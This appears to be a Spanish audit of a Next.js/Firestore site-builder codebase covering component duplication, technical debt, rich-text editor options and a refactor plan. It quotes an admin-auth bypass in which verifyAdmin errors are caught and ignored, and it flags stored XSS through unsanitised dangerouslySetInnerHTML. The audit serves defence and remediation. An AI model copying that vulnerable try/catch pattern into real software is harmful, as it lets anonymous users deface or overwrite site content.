| `/api/admin/users` | `GET`, `PUT` | `await verifyAdmin(request)` estricto | 🔒 Protegida |
| `/api/admin/pages/[pageId]` | `GET`, `POST`, `PUT` | **Bypass de Autenticación Crítico (Ver abajo)** | 🚨 **VULNERABLE** |

---

### 5.6 Hallazgo Crítico de Seguridad: Bypass en `/api/admin/pages/[pageId]`

En el archivo [`app/api/admin/pages/[pageId]/route.js`](file:///c:/Users/Gabriel/Documents/coruxstudio/CoreReset/app/api/admin/pages/%5BpageId%5D/route.js#L148-L153), en el método `POST` (del que también depende `PUT` en la línea 326):

```javascript
// app/api/admin/pages/[pageId]/route.js:148-153
try {
  await verifyAdmin(request);
} catch (authErr) {
  console.warn(`[API pages/${params?.pageId}] verifyAdmin fallback warning:`, authErr.message);
}

// Continúa la ejecución sin verificar si el usuario es admin...
const rawPageId = params?.pageId;
...
await docRef.set(finalRecord);
```

> [!CAUTION]
> **VULNERABILIDAD CRÍTICA:**  
> La llamada a `verifyAdmin(request)` está envuelta en un bloque `try/catch` que **captura la excepción `AuthError` y no interrumpe la ejecución ni devuelve un código 401/403**.  
> En consecuencia, **cualquier petición HTTP anónima sin autenticar puede ejecutar un `POST` o `PUT` contra `/api/admin/pages/about`, `/api/admin/pages/brands`, `/api/admin/pages/catalog` o `/api/admin/pages/home` y alterar o borrar el contenido del sitio web público**.

---

## 6. Análisis de la Sectorización y Duplicación de Código

### 6.1 Volumen del Editor en el Código Fuente

El subsistema de edición visual representa una porción masiva de la base de código frontend:

- `components/admin/Inspector.jsx`: **7,128 líneas**
- `components/admin/SimpleEditorView.jsx`: **4,614 líneas**
- `components/admin/HomepageEditor.jsx`: **3,393 líneas**
- `components/builder/ElementRenderer.jsx`: **1,424 líneas**
- `components/builder/FreeTransformWrapper.jsx`: **974 líneas**
- `components/admin/CatalogInspector.jsx`: **860 líneas**
- `components/builder/SectionRenderer.jsx`: **815 líneas**
- `components/admin/CatalogCanvasPreview.jsx`: **778 líneas**
- `components/admin/BrandsInspector.jsx`: **286 líneas**
- `components/admin/BrandsCanvasPreview.jsx`: **253 líneas**
- **Total de la suite de edición:** **> 20,500 líneas de código**.

---

### 6.2 Nivel de Fragmentación y Código Duplicado

Existe una marcada disparidad arquitectónica entre las páginas:

1. **Inicio (`home`) vs Sobre Nosotros (`about`):**  
   - Ambas páginas utilizan el modelo canónico de `PageRenderer` (`sections -> containers -> elements`).
   - Sin embargo, `about` se edita a través de un canvas secundario (`AboutCanvasPreview.jsx`) y tiene su propio sistema de autoguardado desacoplado en `HomepageEditor.jsx:297`, en lugar de compartir el pipeline de guardado principal.
2. **Catálogo (`catalog`) y Marcas (`brands`):**  
   - **No utilizan el catálogo de elementos ni secciones del builder.**
   - Sus vistas previas (`CatalogCanvasPreview.jsx`, `BrandsCanvasPreview.jsx`) son componentes JSX específicos que emulan pantallas completas de tienda.
   - Sus inspectores (`CatalogInspector.jsx`, `BrandsInspector.jsx`) duplican controles de color, controles de espaciado, botones de subir imagen y selectores de temas que ya están programados en `Inspector.jsx`.
3. **Duplicación Extrema entre "Modo Fácil" y "Modo Pro":**  
   - `SimpleEditorView.jsx` (4,614 líneas) no reutiliza de forma modular los submódulos de `Inspector.jsx` ni los componentes de `HomepageEditor.jsx`.
   - Vuelve a implementar de forma monolítica pestañas de estilos, acordeones de capas, selectores de colores hexadecimales, listas de productos y tarjetas de previsualización. Aproximadamente **3,000 líneas son redundantes**.

---

## 7. Evaluación: Puntos Fuertes, Problemas, Riesgos y Deuda Técnica

### 7.1 Puntos Fuertes de la Arquitectura Actual

1. **Motor Dual Viewport Excepcional (`lib/builder/viewport.js`):**  
   El aislamiento de geometrías (`x`, `y`, `width`, `height`, `fontSize`, `alignment`) entre PC y Móvil está resuelto con precisión matemática, impidiendo que los ajustes en una pantalla desconfiguren la otra.
2. **Topes de Reducción Inteligentes (`SectionHeightResizeHandle.jsx:75`):**  
   El tirador de altura inspecciona los elementos hijos del DOM para calcular el punto inferior más bajo (`maxElementBottomRef`) y bloquear el encogimiento, evitando que el usuario chafe o corte contenidos involuntariamente.
3. **Separación Estricta entre Contenido y Shaders Complejos:**  
   Componentes gráficos avanzados como el Halo (`AboutHaloVariant.jsx`) y fondos de partículas Three.js/Vanta se mantienen como componentes de código protegidos y desacoplados del CMS editable, respetando el rendimiento de hardware (`lib/motion/performance.js`).
4. **Reglas de Firestore de Confianza Cero (`firestore.rules`):**  
   El catálogo, precios, pedidos y páginas están blindados contra escrituras directas desde el cliente en la base de datos principal.

---

### 7.2 Problemas Críticos y Riesgos de Seguridad

1. **Bypass de Verificación Admin en `/api/admin/pages/[pageId]` (Líneas 148-153):**  
   Permite la manipulación o defacement de páginas a cualquier actor no autenticado en la red.
2. **Falta de Saneamiento contra Stored XSS:**  
   `dangerouslySetInnerHTML` en `rich_text` (`ElementRenderer.jsx:413`) e `InlineSvg` (`InlineSvg.jsx:115`) sin filtrado con DOMPurify.
3. **Inyección de Imágenes en Base64 que Amenazan el Límite de 1 MiB:**  
   En servidores de producción Vercel, `saveBase64ImagesRecursively` en `app/api/admin/pages/[pageId]/route.js:39` omite el guardado a disco y escribe el Base64 directamente en Firestore. Dos imágenes de alta resolución superan el límite del documento y rompen el guardado para siempre.
4. **Ausencia de `storage.rules` Versionadas:**  
   Falta de gobierno declarativo sobre los permisos de Cloud Storage.

---

### 7.3 Deuda Técnica Demostrada

1. **Hipertrofia de Componentes (Monolitos Inmanejables):**  
   `Inspector.jsx` (7,128 líneas) y `SimpleEditorView.jsx` (4,614 líneas) son extremadamente frágiles ante cambios. Rompen el principio de responsabilidad única y elevan el coste de depuración y pruebas unitarias.
2. **Doble Lectura Innecesaria en Portada (`useHomepage.js:50-75`):**  
   La web pública ejecuta simultáneamente un `fetch` a `/api/homepage` y una suscripción `onSnapshot` a `pages/home`, consumiendo el doble de cuota de red y lecturas de Firestore por visita.
3. **Inexistencia de Versionado / Rollback en Base de Datos:**  
   Si un administrador publica un cambio erróneo, la versión previa queda irrecuperable en Firestore de forma instantánea.
4. **Falta de Invalidación de Caché (ISR):**  
   `/api/homepage` tiene una caché de 30 segundos pero no escucha las escrituras de `/api/admin/homepage`.

---

## 8. Opciones de Evolución (Solo Análisis y Evaluación)

### 8.1 Opción A: Texto Enriquecido por Palabra y Experiencia Tipo Documento

> [!NOTE]
> **Aclaración sobre "Editor Tipo Google Docs":**  
> No existe ningún componente o SDK embebible oficial de Google Docs para aplicaciones web. Las suites que ofrecen esa experiencia (barra flotante contextual, selección por palabra, fuentes y colores inline) se construyen sobre frameworks de edición enriquecida como **Tiptap (ProseMirror)** o **Lexical (Meta)**.

#### Comparativa Técnica:

| Criterio | Mantener y Ampliar Sistema Actual | Tiptap (Headless ProseMirror) | Lexical (Meta) |
| :--- | :--- | :--- | :--- |
| **Enfoque** | Añadir marcado tipo BBCode o regex en `content.text`. | Editor headless modular basado en extensiones. | Framework extensible de estados y nodos de Meta. |
| **Esfuerzo** | Alto (reinventar el parsing de rangos de texto). | **Medio** (integración limpia con React y Tailwind). | Alto (curva de aprendizaje compleja de conceptos de nodos). |
| **Riesgo** | Muy alto (bugs en cursor, saltos de línea y deselección). | **Bajo** (motor ProseMirror maduro y probado en producción). | Medio. |
| **Peso del Bundle** | 0 KB adicionales. | **~35 - 45 KB gzipped**. | ~25 - 35 KB gzipped. |
| **Licencia** | Propietaria. | **MIT**. | **MIT**. |
| **Renderizado SSR** | Inmediato (texto plano). | Soporta `generateHTML()` en servidor sin montar editor. | Requiere servidor Node con serializador de nodos. |
| **Formato en Firestore** | String plano con tags especiales. | **JSON AST estructurado** o cadena **HTML limpio**. | JSON State Tree de Lexical. |
| **Impacto en i18n** | Complejo con variables. | Admite traducción de nodos de texto respetando marcas. | Requiere serializar texto plano para traductores. |

#### Estrategia de Migración de Textos Sin Romper la Portada Viva:
- **Almacenamiento Dual / Retrocompatible:**  
  Si `element.content.html` o `element.content.json` existe, se renderiza con el nuevo formateador; si solo existe `element.content.text` (antiguo), se renderiza con la función actual.
- **Aspecto Idéntico Garantizado:**  
  La fuente, tamaño y color por defecto se heredan de `element.style` y `element.viewports`. Las marcas por palabra solo se aplican como overrides puntuales (`<span style="...">`).

---

### 8.2 Opción B: Editor Unificado con Todos los Elementos en Cualquier Página

| Opción | Compatibilidad con Datos Actuales | Riesgo para la Web Pública | Esfuerzo Estimado |
| :--- | :--- | :--- | :--- |
| **1. Mantener Arquitectura Actual** | 100% compatible. | Mantiene los riesgos de seguridad y la duplicación de 15,000 líneas. | 0 h iniciales (alto coste continuo de mantenimiento). |
| **2. Refactor Incremental hacia Catálogo Único** *(Recomendada)* | **100% compatible sin pérdida de datos.** | **Mínimo.** Se realiza componente a componente bajo pruebas. | Medio (migración por fases en pasos pequeños). |
| **3. Editor Nuevo desde Cero** | Alto riesgo de migración y pérdida de propiedades de viewport. | Crítico (posible regresión masiva en la tienda viva). | Muy Alto (rehacer 20,000 líneas de código). |

---

### 8.3 Recomendación Razonada y Orden de Trabajo en Pasos Pequeños y Reversibles

> [!TIP]
> **Recomendación:** Optar por la **Opción 2 (Refactor Incremental hacia Catálogo Único)** combinada con la integración de **Tiptap** únicamente en los componentes de texto.

#### Orden de Trabajo Propuesto (Fases Reversibles):

```
[FASE 1: Blindaje de Seguridad y Errores Críticos (Inmediato)]
  ├── Reparar bypass de verifyAdmin en /api/admin/pages/[pageId]/route.js
  ├── Añadir DOMPurify a rich_text y saneamiento a InlineSvg
  └── Desacoplar guardado de imágenes Base64 obligando a subir vía /api/admin/upload

[FASE 2: Descomposición de Monolitos de Inspector (Sin alterar Firestore)]
  ├── Extraer controles comunes de Inspector.jsx en micro-componentes reutilizables:
  │   ├── ColorPickerField.jsx
  │   ├── TypographyControlGroup.jsx
  │   └── SpacingSliderGroup.jsx
  └── Reutilizar esos submódulos en CatalogInspector y BrandsInspector (eliminando duplicados)

[FASE 3: Unificación del Modelo de Secciones para Catálogo y Marcas]
  ├── Permitir que Catálogo y Marcas admitan sections estándar de PageRenderer
  │   en su cabecera y pie, manteniendo sus bloques especializados como secciones bloqueadas
  └── Garantizar que cualquier elemento del catálogo del builder pueda insertarse en ellas

[FASE 4: Formato Enriquecido por Palabra con Tiptap]
  ├── Instalar dependencias headless de Tiptap (@tiptap/core, @tiptap/react, @tiptap/starter-kit)
  ├── Crear RichTextInlineEditor.jsx con bubble-menu flotante
  └── Mantener fallback retrocompatible para elementos antiguos con content.text plano
```

---

## 9. Preguntas Abiertas para Decisión del Usuario

1. **Prioridad del parche de seguridad:** ¿Deseas que preparemos un parche inmediato para cerrar la vulnerabilidad de `verifyAdmin` en `app/api/admin/pages/[pageId]/route.js` antes de cualquier otra tarea?
2. **Estrategia para el "Modo Fácil" (`SimpleEditorView.jsx`):** Dado que duplica más de 4,600 líneas de código respecto al Modo Pro, ¿se debe conservar esta doble experiencia para administradores no técnicos, o se prefiere simplificar el editor principal en una única vista pulida?
3. **Formato preferido para texto enriquecido:** Para el formato por palabra, ¿prefieres persistir en Firestore como marcado **HTML limpio sanitizado** (más rápido de renderizar en Server Components) o como **JSON AST de Tiptap** (más estricto y fácil de traducir programáticamente)?
4. **Política de subida de imágenes:** ¿Confirmas que ninguna imagen deba jamás serializarse en Base64 dentro de los documentos de Firestore, obligando a que pasen siempre por subida previa a Cloud Storage?
